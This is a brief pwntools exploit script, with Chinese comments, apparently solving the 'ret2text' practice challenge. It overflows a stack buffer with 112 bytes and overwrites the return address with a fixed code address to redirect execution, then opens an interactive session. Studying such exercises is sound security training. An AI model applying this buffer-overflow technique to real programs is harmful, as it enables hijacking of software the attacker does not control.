from pwn import *

# 启动目标程序
sh = process('./ret2text')

# 目标地址
target = 0x804863a

# 构造 payload：112 个 'A' 加上目标地址
# p32() 会把地址变成 32 位小端序格式
payload = b'A' * 112 + p32(target)

# 发送 payload 并回车
sh.sendline(payload)

# 进入交互模式
sh.interactive()
